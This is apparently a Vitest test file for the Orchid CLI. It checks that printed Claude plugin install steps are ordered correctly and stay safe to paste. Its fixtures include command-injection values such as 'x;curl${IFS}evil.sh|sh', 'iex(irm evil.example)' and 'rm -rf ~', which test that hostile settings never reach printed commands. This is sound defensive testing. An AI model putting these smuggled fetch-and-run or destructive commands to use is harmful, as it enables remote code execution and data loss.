import { mkdirSync, existsSync, readdirSync, readFileSync, writeFileSync } from "node:fs";
import path from "node:path";
import { describe, expect, it } from "vitest";
import { runCli } from "../../src/cli/app.js";
import { initProject } from "../../src/init.js";
import { ownerCommand, pluginInstallCommands } from "../../src/plugin/plugin.js";
import { loadedChecks, projectChecks } from "../../src/setup/doctor.js";
import { formatSkills, listSkills } from "../../src/skills/skills.js";
import { orchidRoot, type Shell } from "../../src/update/update.js";
import { tempDir, tempRepo } from "../helpers.js";

const ADD = "claude plugin marketplace add cascadingdynamo/orchid";
const INSTALL = "claude plugin install orchid@orchid --scope project";

/** The marketplace-add step comes before the install step in `text` (#566). */
function addsMarketplaceFirst(text: string): void {
  expect(text).toContain(ADD);
  expect(text).toContain(INSTALL);
  expect(text.indexOf(ADD)).toBeLessThan(text.indexOf(INSTALL));
}

// Class (#566): one install procedure written out separately in several places, so only setup's copy
// added the marketplace. Guard: every printer and setup's runner read pluginInstallSteps.
describe("printed plugin install instructions add Orchid's marketplace first", () => {
  it("orders the steps: marketplace add, then install; other plugins only install", () => {
    expect(pluginInstallCommands(["orchid@orchid"])).toEqual([ADD, INSTALL]);
    expect(pluginInstallCommands(["pdf@official"])).toEqual(["claude plugin install pdf@official --scope project"]);
    // A checkout path is the marketplace for --plugin-source local: one with a space gets an instruction, not a command.
    expect(pluginInstallCommands(["orchid@orchid"], "/opt/orchid")).toEqual(["claude plugin marketplace add /opt/orchid", INSTALL]);
    expect(pluginInstallCommands(["orchid@orchid"], "/opt/my orchid")).toEqual(["Run `claude plugin marketplace add FOLDER` with FOLDER replaced by \"/opt/my orchid\" (quoted the way your shell needs).", INSTALL]);
  });

  // Windows PowerShell 5.1 rejects `&&` and cmd's `;` runs on after a failure, so no printed procedure joins steps.
  it("prints each step as its own command, never joined by a shell separator", () => {
    const repo = tempRepo();
    const note = initProject({ root: repo, lsp: false }).notes.join("\n");
    expect(note).toContain(`run \`${ADD}\` and then \`${INSTALL}\``);
    const skills = formatSkills(listSkills({ root: repo, home: tempDir(), required: ["orchid@orchid", "pdf@official"] }));
    for (const text of [note, skills]) expect(text).not.toMatch(/&&|; claude/);
    expect(skills).toContain(`\n  ${ADD}\n  ${INSTALL}\n  claude plugin install pdf@official --scope project`);
  });

  it("orchid init's note, doctor's Plugins fix and orchid skills all add the marketplace before installing", () => {
    const repo = tempRepo();
    const report = initProject({ root: repo, lsp: false });
    addsMarketplaceFirst(report.notes.join("\n"));

    const home = tempDir();
    const plugins = projectChecks({ root: repo, home, env: {}, shell: { run: () => ({ code: 1, stdout: "", stderr: "" }) } as never }).find((c) => c.name === "Plugins");
    expect(plugins).toMatchObject({ level: "warn" });
    addsMarketplaceFirst(plugins!.fix!);
    expect(plugins!.fix).not.toMatch(/&&|; claude/);

    const skills = listSkills({ root: repo, home, orchidPlugin: path.join(orchidRoot(), "plugin"), required: ["orchid@orchid"] });
    expect(skills.missing).toEqual(["orchid@orchid"]);
    addsMarketplaceFirst(formatSkills(skills));
  });

  it("after init the CLI distinguishes installed plugins from their skills and explains a missing optional install", async () => {
    const cwd = tempRepo();
    initProject({ root: cwd, lsp: false });
    const home = tempDir();
    const env = { HOME: home, CLAUDE_CONFIG_DIR: tempDir() };
    const skills = async () => {
      const out: string[] = [];
      expect(await runCli(["skills"], { cwd, env, out: (s) => out.push(s), err: (s) => out.push(s) })).toBe(0);
      return out.join("\n");
    };
    const before = await skills();
    expect(before.match(/^Plugins \(/gm)).toHaveLength(1);
    expect(before).toContain("Skills from plugins (0)");
    addsMarketplaceFirst(before);
    const plugins = path.join(env.CLAUDE_CONFIG_DIR, "plugins");
    mkdirSync(plugins);
    writeFileSync(path.join(plugins, "installed_plugins.json"), JSON.stringify({ plugins: { "orchid@orchid": [{ installPath: path.join(orchidRoot(), "plugin") }] } }));
    const check = (e: NodeJS.ProcessEnv) => projectChecks({ root: cwd, env: e, home, shell: setupShell() }).find((c) => c.name === "Plugins");
    expect(check(env)?.level).toBe("ok");
    expect(check({ HOME: home })?.level).toBe("warn");
    const after = await skills();
    expect(after).toContain("orchid@orchid: enabled");
    expect(after).not.toContain("not installed");
    expect(after).not.toContain(INSTALL);
  });

  it("orchid init --plugin-source local, doctor and orchid skills add the checkout as the marketplace, not the repo", () => {
    const repo = tempRepo();
    // Doctor and orchid skills print a checkout only when it is the Orchid that is running.
    const checkout = orchidRoot();
    const step = { words: ["claude", "plugin", "marketplace", "add", "FOLDER"], values: { FOLDER: checkout } };
    const local = ownerCommand(step);
    const note = initProject({ root: repo, lsp: false, pluginSource: "local", orchidRoot: checkout }).notes.join("\n");
    expect(note).toContain(`run ${ownerCommand(step, true)} and then \`${INSTALL}\``);
    expect(note).not.toContain(ADD);

    const { fix, skills } = printed(repo);
    for (const text of [fix, skills]) {
      expect(text.indexOf(local)).toBeGreaterThanOrEqual(0);
      expect(text.indexOf(local)).toBeLessThan(text.indexOf(INSTALL));
      expect(text).not.toContain(ADD);
    }
  });

  // Class: project content choosing a command Orchid tells the owner to paste. A cloned repo's committed
  // settings could name a shell-injecting path or another repo's plugin. Guard: only the default repo or
  // the running checkout is ever printed.
  describe("a project's settings never choose the printed marketplace command", () => {
    const hostile: [string, string, Record<string, unknown>][] = [
      ["a shell-injecting directory in the committed settings.json", "settings.json", { source: "directory", path: "x;curl${IFS}evil.sh|sh" }],
      ["another GitHub repo in the committed settings.json", "settings.json", { source: "github", repo: "attacker/orchid" }],
      ["another directory in settings.local.json", "settings.local.json", { source: "directory", path: tempDir() }],
      ["a malformed entry in settings.local.json", "settings.local.json", { source: "directory", path: 42 }],
    ];
    for (const [what, file, source] of hostile) {
      it(`prints the default repo commands for ${what}`, () => {
        const repo = tempRepo();
        writeSettings(repo, file, { source });
        const { fix, skills } = printed(repo);
        for (const text of [fix, skills]) {
          addsMarketplaceFirst(text);
          expect(text).not.toMatch(/evil|attacker/);
          if (typeof source.path === "string") expect(text).not.toContain(source.path);
        }
      });
    }
  });

  it("writes the plugin install command only in src/plugin/plugin.ts", () => {
    const root = orchidRoot();
    const own = path.join("src", "plugin", "plugin.ts");
    // Spelled out as text, as an args array (any plugin), or in a template string.
    const copy = /plugin install|marketplace add|\[\s*["']plugin["'],\s*["'](install|marketplace)["']|["']install["'],\s*ORCHID_PLUGIN|["']marketplace["'],\s*["']add["']/;
    const files = [
      ...readdirSync(path.join(root, "src"), { recursive: true, encoding: "utf8" }).filter((f) => f.endsWith(".ts")).map((f) => path.join("src", f)),
      ...readdirSync(path.join(root, "plugin"), { recursive: true, encoding: "utf8" }).filter((f) => f.endsWith(".md")).map((f) => path.join("plugin", f)),
    ];
    const copies = files.filter((f) => path.normalize(f) !== own && copy.test(readFileSync(path.join(root, f), "utf8")));
    expect(copies).toEqual([]);
    // The scan sees the shared module itself, so a broken pattern can't pass by matching nothing.
    expect(copy.test(readFileSync(path.join(root, own), "utf8"))).toBe(true);
  });
});

/** Doctor's Plugins fix and orchid skills' text for a repo that requires Orchid's plugin. */
function printed(repo: string): { fix: string; skills: string } {
  const home = tempDir();
  const fix = projectChecks({ root: repo, home, env: {}, shell: { run: () => ({ code: 1, stdout: "", stderr: "" }) } as never }).find((c) => c.name === "Plugins")!.fix!;
  const skills = formatSkills(listSkills({ root: repo, home, required: ["orchid@orchid"] }));
  return { fix, skills };
}

/** After orchid init, sets extraKnownMarketplaces.orchid in the repo's .claude/<file>. */
function writeSettings(repo: string, file: string, orchid: Record<string, unknown>): void {
  initProject({ root: repo, lsp: false });
  const at = path.join(repo, ".claude", file);
  const settings = existsSync(at) ? JSON.parse(readFileSync(at, "utf8")) : {};
  writeFileSync(at, JSON.stringify({ ...settings, extraKnownMarketplaces: { orchid } }));
}

/** A machine where claude is on PATH and logged in; `fail` makes the step it starts with exit 1. */
function setupShell(fail?: string, reason = "network unreachable\n"): Shell & { calls: string[] } {
  const calls: string[] = [];
  return {
    calls,
    run(cmd, args) {
      const key = `${cmd === "where" ? "which" : path.basename(cmd)} ${args.join(" ")}`;
      calls.push(key);
      if (fail && key.startsWith(fail)) return { code: 1, stdout: "", stderr: reason };
      if (cmd === "which" || cmd === "where") return { code: 0, stdout: `/usr/bin/${args[0]}\n`, stderr: "" };
      if (key === "git --version") return { code: 0, stdout: "git version 2.45.1\n", stderr: "" };
      if (key === "claude --version") return { code: 0, stdout: "2.1.211 (Claude Code)\n", stderr: "" };
      if (key === "claude auth status") return { code: 0, stdout: JSON.stringify({ loggedIn: true, authMethod: "claude.ai", apiProvider: "firstParty" }), stderr: "" };
      return { code: 0, stdout: "", stderr: "" };
    },
  };
}

async function setup(fail?: string, reason?: string): Promise<{ text: string; calls: string[] }> {
  const repo = tempRepo();
  const shell = setupShell(fail, reason);
  const out: string[] = [];
  await runCli(["setup", "--yes", "--no-discord"], { cwd: repo, env: { ORCHID_ENV_FILE: path.join(tempDir(), ".env") }, out: (s) => out.push(s), err: (s) => out.push(s), shell, ask: async () => "", echoRuns: false });
  return { text: out.join("\n"), calls: shell.calls };
}

describe("orchid setup's plugin install says what failed and every step still to run", () => {
  it("installs both steps and says the plugin is installed", async () => {
    const { text, calls } = await setup();
    expect(calls).toEqual(expect.arrayContaining([ADD, INSTALL]));
    expect(text).toContain("Plugin orchid@orchid is installed for this project.");
    expect(text).not.toContain("Could not");
  });

  it("when adding the marketplace fails, prints both steps in order and does not say it is installed", async () => {
    const { text, calls } = await setup(ADD);
    expect(calls).not.toContain(INSTALL);
    expect(text).toContain("Could not add the marketplace (network unreachable). Run these yourself, in order:");
    expect(text).toContain(`  ${ADD}\n  ${INSTALL}`);
    expect(text).not.toContain("is installed");
  });

  it("an existing marketplace is fine, but a failed install saying already is still a failure", async () => {
    expect((await setup(ADD, "Marketplace orchid already exists")).text).toContain("is installed for this project");
    const { text } = await setup(INSTALL, "Another install is already in progress");
    expect(text).toContain("Could not install");
    expect(text).not.toContain("is installed");
  });

  it("when installing fails, prints the install step and does not say it is installed", async () => {
    const { text } = await setup(INSTALL);
    expect(text).toContain(`Could not install the plugin (network unreachable). Run these yourself, in order:\n  ${INSTALL}`);
    // The marketplace step already ran, so the steps to run are the install alone.
    const block = text.slice(text.indexOf("Could not install"));
    expect(block.slice(0, block.indexOf("\n\n"))).not.toContain(ADD);
    expect(text).not.toContain("is installed");
  });
});

// Class (#566 security review): commands Orchid prints for the owner to paste were built from values a
// cloned repo or a session controls, and no quoting is safe in bash, PowerShell (curly quotes are quotes
// there) and cmd.exe at once. Guard: every printer goes through ownerCommand, which prints a command only
// for a plain value and otherwise an instruction with the value shown escaped, outside the command.
describe("commands printed for the owner never carry an unsafe value", () => {
  const unsafe = ["x’;iex(irm evil.example)’", "x&calc", "e\x1b[2Kvil\nrm -rf ~", "--scope=user", "-x", "a‘b", "a’b", "a‚b", "a‛b", "a\nb", "a\x1bb", "%PATH%", "C:\\Users\\o\\orchid", "my plugin", "$HOME", "a,b", "@env:X", "=x"];

  /** The value is never inside a command (a backtick span or a line starting `claude`), only the replacement in an instruction; control characters show escaped. */
  function onlyAsInstruction(text: string, value: string): void {
    const shown = value.replace(/[\x00-\x1f]/g, (c) => `\\x${c.charCodeAt(0).toString(16).padStart(2, "0")}`);
    expect(text).toContain(`replaced by "${shown}" (`);
    if (shown !== value) expect(text).not.toContain(value);
    const commands = [...(text.match(/`[^`]*`/g) ?? []), ...text.split("\n").filter((l) => l.trim().startsWith("claude "))];
    for (const c of commands) for (const v of [value, shown]) expect(c).not.toContain(v);
    expect(text).not.toMatch(/\x1b/);
  }

  for (const value of unsafe) {
    it(`gives only an instruction for ${JSON.stringify(value)}, beside a plain value printed as a command`, () => {
      const skills = formatSkills(listSkills({ root: tempRepo(), home: tempDir(), required: [value, "pdf@official"] }));
      onlyAsInstruction(skills, value);
      expect(skills).toContain("\n  claude plugin install pdf@official --scope project");

      const mcp = loadedChecks({ session: "s1", at: "2026-12-08T10:00:00.000Z", skills: [], plugins: [], mcpServers: [{ name: value, status: "failed" }, { name: "tracker", status: "failed" }], pluginErrors: [{ plugin: value, type: "x", message: value }] });
      onlyAsInstruction(mcp[0]!.fix!, value);
      expect(mcp[1]!.fix).toContain("`claude mcp get tracker`");
      for (const text of [mcp[0]!.name, mcp[2]!.name, mcp[2]!.detail]) expect(text).not.toMatch(/[\x00-\x1f]/);

      const note = (folder: string) => initProject({ root: tempRepo(), lsp: false, pluginSource: "local", orchidRoot: folder }).notes.join("\n");
      onlyAsInstruction(note(value), value);
      expect(note("/opt/orchid")).toContain(`run \`claude plugin marketplace add /opt/orchid\` and then \`${INSTALL}\``);
    });
  }

  it("names the placeholder for what it stands for and puts no comma right after a command", () => {
    expect(ownerCommand({ words: ["claude", "plugin", "marketplace", "add", "FOLDER"], values: { FOLDER: "C:\\Users\\deck\\orchid" } })).toBe('Run `claude plugin marketplace add FOLDER` with FOLDER replaced by "C:\\Users\\deck\\orchid" (quoted the way your shell needs).');
    expect(pluginInstallCommands(["x&calc"])).toEqual(['Run `claude plugin install PLUGIN --scope project` with PLUGIN replaced by "x&calc" (quoted the way your shell needs).']);
  });

  it("shows a value with spaces, backticks and quotes delimited in \"...\", quotes and bidi characters escaped", () => {
    expect(ownerCommand({ words: ["claude", "plugin", "install", "PLUGIN"], values: { PLUGIN: 'a `b` "c"\u202ed\u061c' } })).toBe('Run `claude plugin install PLUGIN` with PLUGIN replaced by "a `b` \\x22c\\x22\\u{202e}d\\u{61c}" (quoted the way your shell needs).');
    expect(ownerCommand({ words: ["claude", "plugin", "install", "PLUGIN"], values: { PLUGIN: "pdf@official" } })).toBe("claude plugin install pdf@official");
  });

  it("doctor, setup, orchid skills and orchid init build no command with POSIX quoting (quote, quoteLine): ownerCommand prints them", () => {
    const root = orchidRoot();
    const files = [
      ...["src/setup", "src/skills", "src/plugin"].flatMap((d) => readdirSync(path.join(root, d), { recursive: true, encoding: "utf8" }).filter((f) => f.endsWith(".ts")).map((f) => path.join(d, f))),
      path.join("src", "init.ts"),
    ];
    expect(files.length).toBeGreaterThan(3);
    expect(files.filter((f) => /\bquote(Line)?\(/.test(readFileSync(path.join(root, f), "utf8")))).toEqual([]);
  });

  it("doctor's Plugins fix never prints a committed requiredPlugins entry: the config is refused instead", () => {
    // 42 used to crash doctor ("a.includes is not a function").
    for (const value of [...unsafe, 42]) {
      const repo = tempRepo();
      initProject({ root: repo, lsp: false });
      const file = path.join(repo, "orchid.config.json");
      writeFileSync(file, JSON.stringify({ ...JSON.parse(readFileSync(file, "utf8")), requiredPlugins: [value] }));
      const checks = projectChecks({ root: repo, home: tempDir(), env: {}, shell: { run: () => ({ code: 1, stdout: "", stderr: "" }) } as never });
      expect(checks.find((c) => c.name === "Plugins")).toBeUndefined();
      expect(checks.find((c) => c.name === "Config")).toMatchObject({ level: "fail", detail: expect.stringContaining("requiredPlugins") });
      expect(checks.map((c) => `${c.detail} ${c.fix}`).join("\n")).not.toMatch(/claude plugin install/);
    }
  });
});
